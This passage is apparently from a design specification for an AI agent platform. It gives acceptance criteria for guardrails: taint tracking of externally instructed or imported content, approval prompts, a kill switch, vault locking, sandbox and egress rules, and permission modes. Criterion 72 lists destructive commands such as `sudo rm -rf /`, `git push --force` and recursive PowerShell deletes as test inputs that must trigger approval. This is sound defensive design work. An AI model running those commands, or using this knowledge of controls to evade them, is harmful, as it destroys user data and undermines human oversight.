63. `[linux-ci]` Memory taint (core4#13): recalling an entry stored `tainted = 1` (imported, or
    written by an external-instruction run) taints the session; after the user marks it reviewed
    it no longer does; an imported entry that asked to be pinned is stored unpinned.
64. `[linux-ci]` Host calls (edge4#4, edge4#12; fake host Core): `home.mcp.call` for a tool the
    desktop's rules make `ask`, sent with no host approval, raises an approval on the desktop and
    executes nothing before the answer; a `home.memory.write` to workspace scope reported with
    `taint: none` asks; an `on: 'desktop'` worker for a host caller starts tainted; a deferred
    `remember` recorded as tainted on the host is decided tainted although the desktop session is
    clean.
65. `[linux-ci]` Per-target acknowledgement (core4#10): acknowledging the unsandboxed local Windows
    target leaves an agentless host without a sandbox capped at `auto-edit` until that host is
    acknowledged; turning `allowUnsandboxed` off from a device with settings access succeeds,
    turning it on fails `rpc.forbidden`.
66. `[linux-ci]` Imported tasks (work4#13): a routing start of a task imported by sync runs as the
    `routing_principal`, tainted, capped at `auto-edit`; an inbound sync of the link afterwards
    leaves a higher `chain_depth` and a lower `origin_mode_cap` unchanged.
67. `[linux-ci]` Locked vault (R74, core5#1): while locked, engaging the kill switch succeeds,
    writes a `guardrail_narrowings` row and no covered row, and denies `killed` at once; after a
    Core restart it is still engaged before unlock, and after unlock it is signed with every rule
    still present and no integrity report (L03 §10 #42); releasing it while locked fails
    `vault.locked`; creating an allow rule, creating an `ask` rule or turning on `allowUnsandboxed`
    fails `vault.locked`; a `guardrail_state` row whose epoch is older than the anchor's (a copied
    earlier state), or one set to `unsigned` without the anchor's `reset` marker, is treated as
    failing every covered table (grant rows deleted, `ask` rules kept, modes capped at `ask`).
68. `[linux-ci]` `always-allow` while locked (core5#9): answering a `tool` approval `always-allow`
    with the vault locked runs the call once, returns `ruleCreated: false`, writes no
    `guardrail_rules` row, and the next identical call asks again.
69. `[linux-ci]` Integrity surface (core5#10): `guardrails.state.integrity` has exactly the keys
    `reviewPending`, `resets` and `anchorUnconfirmed`; after a reset `resets` lists the row with its
    found values, and `anchorUnconfirmed` is `null` while the anchor is confirmed.
70. `[linux-ci]` Uncovered inputs (core5#8): deleting a tainted session's `session_taint` row with a
    foreign connection while the Core runs leaves the session `tainted` for that process (the next
    `send` still asks `tainted_sensitive`); inserting a `run_budget_extensions` row with a foreign
    connection does not raise the run's budget in that process.
71. `[linux-ci]` `unsandboxed_targets` as a `default` table (core5#7): a fresh `win32` database
    decides the local target as allowed without any row and its first unlock reports nothing;
    turning `allowUnsandboxed` off while locked is accepted as a narrowing (an overlay row) and
    applies at once; a signed `local` row with `allow_unsandboxed = 0` that a
    foreign connection deletes is reported `deleted` and caps every mode at `ask`.
72. `[linux-ci]` Wrappers (core5#4): `timeout 5 git push --force` matches an `ask` rule for `git
push` and asks `dangerous_command`; `sudo rm -rf /`, `nice rm -rf ~/x` and `env git push -f`
    ask the same way in `full-access`; `timeout --unknown-opt 5 rm x` is opaque; an allow rule for
    `npm test` does not allow `timeout 60 npm test`. `command git push -f`, `setsid rm -rf ~/x`,
    `find . -exec rm -rf {} +`, `find . -delete`, `git -C x push -f` and `rm -rf "$D"` ask
    `dangerous_command` (guardrails #10; `$D` is a non-literal operand, §5.7.4). On a `win32` target `powershell -c "ri -r -fo
C:\x"` and `cmd /c "del /s C:\x"` are opaque and ask `dangerous_command`; "Always allow" on `cmd
/c dir` proposes the full argv with `rest: 'none'`, and a `cmd` rule with `rest: 'any'` fails
    `rule.too_broad`.
73. `[linux-ci]` Monotonic task provenance (work5#2): a clean `full-access` run edits only the title
    of an imported task (`origin_tainted = 1`, cap `auto-edit`); the task keeps `origin_tainted = 1`
    and the cap, and the next run on it starts tainted and capped at `auto-edit`; a clean run
    reassigning a task a tainted run wrote leaves its taint and depth unchanged.
74. `[linux-ci]` Marked knowledge (work5#3): a tainted run writes `notes.md` into a folder that is a
    `local-folder` knowledge item; after sync a run that receives a chunk of it (search or
    auto-injection) is `tainted`, not only `exposed`, and its `send` asks `tainted_sensitive`; after
    `guardrails.clearFileTaint` and a re-index the chunk only exposes.
75. `[linux-ci]` Host home calls at link loss (edge5#3; fake host link): the desktop keeps the
    approval of a parked `home.mcp.call` answerable after the link drops, executes the call once on
    Allow, and answers the host's repeat with the same `callId` from the stored result without a
    second approval.
76. `[linux-ci]` External instructions on a CLI runtime (sessions #3, guardrails #2, crt #2; fake
    `codex` runtime whose `scope` row is `A`): an `anyone` agent on it without an
    `external_runtime_acks` entry for that runtime and target has an inbound event dropped with
    reason `audience` and an inbox item, and no run starts; `guardrails.enforcement.external`
    returns `ackRequired: true` and the unenforced rows; after the acknowledgement (local-desktop)
    the event runs with `cwd` and the only root `<outputDir>/external/<cnv_id>/`, and the `koda`
    bridge lists no memory, knowledge or global-skill tool; a full-access acknowledgement does not
    count; the native runtime needs none; `import.sanitize` clears the column.
77. `[linux-ci]` External-run skills (agents-data #5): an external-instruction run lists only the
    agent's own skills; `load_skill` and `read_skill_file` on a global skill fail
    `skill.not_available` (L12 §3.3).
78. `[linux-ci]` Approval lifecycle (guardrails #13, sessions #5): two `approvals.retry` on the same
    expired native approval return the same pending approval; Retry runs decide again, so a call
    that an allow rule created meanwhile runs without asking (`approvals.retry` returns `{ ok: true }`,
    no new approval exists, the run goes `queued` and the tool executes once) and one denied
    meanwhile is denied;
    Retry or Continue without it while the kill switch is engaged fails `guardrail.killed`;
    `approvals.continueWithout` on a `limit` or `budget` approval fails `approval.not_continuable`;
    a run with eight pending approvals gets its ninth call denied `too_many_approvals`.
79. `[linux-ci]` Locked vault and caps (guardrails #14): while locked a user `ask` rule still asks
    `rule_ask` and an `allow` rule allows nothing; integrity review pending and anchor unconfirmed
    each cap a `full-access` run at `ask`; while locked, deleting an allow rule succeeds through
    the overlay (`col = '*'`), the rule stops matching at once, and the delete is signed at unlock
    (storage #13).
80. `[linux-ci]` Computer and desktop observations (guardrails #15, agents-data #2): the first
    `computer` screenshot of a desktop session taints the run; a computer-session action on its own
    observation is not asked by step 14; a file written by `browser_download` or by a mediated CLI
    write of a tainted run gets a `tainted_files` row through `Taint.markFile`; at the cap of
    10,000 the new mark is recorded and the oldest dropped, a mark of a missing file first (§2.4).
81. `[linux-ci]` Koda's own state on an SSH host: `read_file` of a path under `~/.koda/` on the host
    other than the three bound paths fails `guardrail.denylisted_path`; an agentless host's sandbox
    has its own network namespace, and `--share-net` is used only for the one call an `egress`
    approval's Allow once lets through on a host without the relay. On the manual macOS host list
    (L24b AC 109): a connection to a macOS host's egress forward without the per-forward token is
    refused and recorded `egress.blocked` (§5.11).
82. `[linux-ci]` The promise of each label of the permission menu (§5.1, §5.3, ADR 0208), through a
    composed Core with a model that calls the tools: for `plan`, `ask`, `auto-edit` and `full-access`,
    chosen on the page of the agent, in a chat of an agent that asks, in a chat of an agent with Full
    access, and as the default in Settings before the agent was made: an edit, a command, a line that
    no rule can describe and a delete are denied, asked or allowed as §5.3 says.
83. `[linux-ci]` An attended `full-access` run in a tainted session executes, deletes, publishes and
    fetches a new address without a question, the first time too, while `spend`, a write that lasts, a
    sensitive file, a new recipient, a bulk delete and a destructive command still ask; unattended,
    the same calls ask (R5841).
84. `[linux-ci]` The opaque lines that an agent writes all day (a `cd` in front, a loop, a
    here-document, `$(…)`, two lines) run in `full-access` and never carry `dangerous_command` below
    it; the lines that hide a program or destroy something carry it in every mode (R5842). On
    `win32` the same holds for the lines of PowerShell and `cmd`, which are judged by their text.
85. `[linux-ci]` "Always allow" on `/bin/zsh -lc 'npm test'` saves a rule for `npm test …` that allows
    the next such call, also in a tainted session, and does not allow `npm publish`; a rule saved with
    the whole line still matches it; a shell of the project or an interactive one is not unwrapped
    (R5843).
86. `[linux-ci]` A mode chosen in a chat above the agent's own (ADR 0208): it holds for that chat
    alone; a device, a locked vault and a changed database raise nothing; a lower mode, a reset and a
    lower mode of the agent afterwards end it; a copy of the chat keeps it; a worker of the same agent
    has it and another agent does not.
87. `[linux-ci]` A mode changed while a run is going: a lower one holds at the next call; a higher one
    holds at the next call when the person who chose it waits for the run at this computer, and not for
    an unattended run, one from a device, a plan, or a CLI whose Full access nobody accepted (R5845).

## 11. Open contract additions

Everything below is in the code since the freeze of M11 (checked name by name on 31 December 2026). The
list stays as the record of where each part came from. What could not be verified against a vendor or a
real machine is in `docs/testing/verify-log.md`. A new request goes here until its owner has taken it.

Requests that the target documents now satisfy were removed: L06, L10, L16, L17 (§5.6.3 keeps
only the policy), L18 (item 7, `egress.blocked` `context`), L19, L20 (item 8, run cache with the
worktree), L21, L23, L24, L24b (item 6, sandbox report and policy re-send), L25, L26 (item 5, `mac`
on `guardrails.*` rows), L29, L03, L00, L11, L12. Applied in the closing pass: L10, L11, L13 and
L12 (R58: external-instruction runs follow `external_memory` / `external_knowledge`, and their
memory and skill writes always ask, §5.6.1, §5.2 step 16), L12 (`create_skill { scope: 'global' }`
always asks, flag `global`, step 16), L06 (fork of imported history starts tainted, §4.3). Open:

1. **Declined in part — edge#13 vs core#5** (decided by R38). File-tool writes into `.git` are
   denied, the sandbox denies writes to git config and hooks, shell writes to git config ask, and
   other shell writes inside the gitdir stay allowed (`git commit`/`git add` in a shell must write
   objects, refs and the index). Owner of any stricter rule: coordinator.
2. **Declined — edge3#6's fix** (host-scoped, pending desktop rules from host approvals). R50 f
   replaces it: "Always allow" on a host approval applies to that run only and creates no rule
   (§5.20).
3. **Declined in part — core3#1's unknown set.** R52 limits `unknown` to `send`, `spend`,
   `publish`, `delete` (and process calls at Core death); `write` + `network` instead joins steps 14
   and 22 (core3#5).
4. **Round 6 requests to other owners** are answered there: L16 §2.2 (`reply_in_place`, its
   registry entry, `suppressPreview`), L11 §5.11 and L10 §5.9 (imported memory, the clamp list, the
   Pin switch), L17 §5.13 and L18 §5.15 (the audience paragraph of §5.6.1, the import provenance
   rule), L18 §5.8 and §5.14 (`deliveredBy`, the per-sender key, plain-text mentions, the reply-tool
   file send), L24b §5.19, §5.23 and §3.2 (the desktop decides every `home.*` call; deferred rows
   store the call-time provenance; `home.mcp.call` timeout = approval expiry + `call_timeout_ms`;
   `hosts.forget` deletes the host's `unsandboxed_targets` row).
5. **Round 7 (review 05).** core5#1 and #11 (§5.19, with L03 §5.14 and L02 §4.4/§5.10: reset
   marker, `ask` rules and narrower budgets kept, `row_versions` never rebuilt, writes while locked
   go to `guardrail_narrowings`); core5#2 (§5.19 covered rows include L08 `tool_definitions`);
   core5#3 (§4.1 retry rows, §5.8.1, §5.16, with L06 §4.1); core5#4 (§5.7.1, §5.7.2 `WRAPPERS`,
   §5.7.4); core5#5 (§5.6.1 per-conversation folder); core5#7 (§2.4 `unsandboxed_targets` as a
   `default` table); core5#8 (§5.19 uncovered decision inputs, §7); core5#9 (§5.8.2 item 5);
   core5#10 (§3.1 integrity shape); work5#2 (§5.6.3); work5#3 (§5.15); work5#13 and edge5#3
   (§5.20). Criteria 25, 32, 37, 67 updated, 68–75 added. This round's requests to other owners are
   answered there: L17 §5.13 and §3.4 (monotonic provenance; host task tools use the calling run's agent), L13
   (per-file taint of marked files at ingest), L14 (external runs list only their conversation's
   artifacts), L10 (the `audience = anyone` dialog names the per-conversation folder), L24b §5.19
   (an in-flight home call is repeated with the same `callId` after reconnect). The closing pass
   added the internal port `Taint.fileMark` (§3.2) that L13 reads, and the message keys of the
   contracts list below.
6. **Round 8 (review 06).** guardrails #1 (§5.6.1 account reads, step 24 `external_read`, AC 25);
   #2 with sessions #3 and core-runtimes-tools #2 (§5.6.1 "CLI runtimes" owns the rule; §3.1
   `guardrails.enforcement.external`; §7; AC 76); #3 (§5.1 device cap, with L06 rows 16b and §5.3;
   AC 20); #4 (§2.4 `egress_hosts.source`, §5.7.1, §5.11 single store; AC 18); #5 and #7 (§5.2
   steps 18 and 24, "Unattended runs", §5.8.1; AC 3); #6 (§5.8.2 item 5; AC 5); #8 (§8; AC 36); #9
   (§5.7.2 Matching, §5.7.3; AC 36); #10 (§5.7.2 `WRAPPERS`, §5.7.4; AC 72); #11 (§5.7.2 Matching;
   AC 8); #12 (§5.9; AC 11); #13 (§3.2, §4.1, §5.8.2 items 4 and 6; AC 78); #14 (§5.1, §5.19, §6;
   AC 79); #15 (§5.2 step 14, §5.15, §5.19, §7; ACs 31, 80). sessions #5 (§3.2, §5.8.2 item 6,
   §5.16), agents-data #2 and #5 (§3.2 `Taint.markFile`, §5.15, §5.6.1 skills; ACs 77, 80), storage
   #13 (§5.19 "Writes"; AC 79) and the `~/.koda/` and agentless-namespace rows of §5.9 and §5.10
   (AC 81). Requests to other owners are listed in the round's report: L05 (external `cwd` and
   bridge, `Taint.markFile` after mediated writes), L10 (`external_runtime_acks`, the dialog rows),
   L12 §3.3, L14 §5.6, L23 §5.1, L08 §5.10, L18 (drop reason `audience`), L03 §5.14 and §7 T15.
   The closing pass applied other documents' requests here: L24b §5.7 (§5.10 `--share-net` only
   for Allow once, §5.11 per-forward credentials on macOS hosts, AC 81), L24 §3.4 and §5.9
   (§5.8.3 desktop-confirm-only calls, `deviceChallenge`, `verifiedUntil`; AC 19), L23 §5.7
   (§5.8.3 `approval.injected_input`), L03 §3.1 (§5.19 writes through `vault.prepareCovered`), and
   §5.6.1 item 3 links L18's `audience` records and L25's `external-runtime` item.

### Contracts (coordinator, at the owning milestone)

- The error code `approval.not_continuable` (§6.1); reason codes
  `preauthorised_send`, `pin_request`; approval details flags `external`, `global`
  and optional `noSandbox: true` (R3271),
  `guardrails.setAllowUnsandboxed` input `{ value, acknowledge?, hostId? }`;
  `approvals.answer` input field `clickAt?` (§3.1; L23 §5.7);
  `guardrails.enforcement` input `hostId` and output `fullAccess`; `guardrails.reviewIntegrity`
  input `{ reviewed: true } | { confirmAnchor: true }`; `guardrails.state` output `integrity`
  (`resets`, `reviewPending`, `anchorUnconfirmed`) and per-target `sandbox`.
- Schema (M3 by R103, Q2; was M7): table `unsandboxed_targets`; `guardrail_state` columns `epoch`, `row_versions`,
  `review_pending` (replacing `row_counts` and `allow_unsandboxed`/`unsandboxed_ack_at`);
  table `guardrail_narrowings` (L03 §2); `tool_definitions.mac` (L08 §2.1);
  `approvals.retry_grant_json` removed (grant in memory, core4#11).
- Strings: `guardrails.reply_in_place_risk`; `approvals.rule_not_saved_vault_locked` (the card
  line of §5.8.2 item 5, "Rule not saved: the vault is locked"); `agents.audience_anyone_folder`
  (L10 §11, named by §5.6.1); the PowerShell alias table is compiled in
  (`core/guardrails/argv/pwsh-aliases.ts`), not a contract.
- Round 8: reason codes `external_read`, `too_many_approvals`; `guardrails.enforcement` output
  `external { ackRequired, unenforced }`; internal port `Taint.markFile`; `egress_hosts.source`
  values `default` | `user`; string `agents.external_runtime_scope_risk`; L10 agent column
  `external_runtime_acks` (owned by L10).
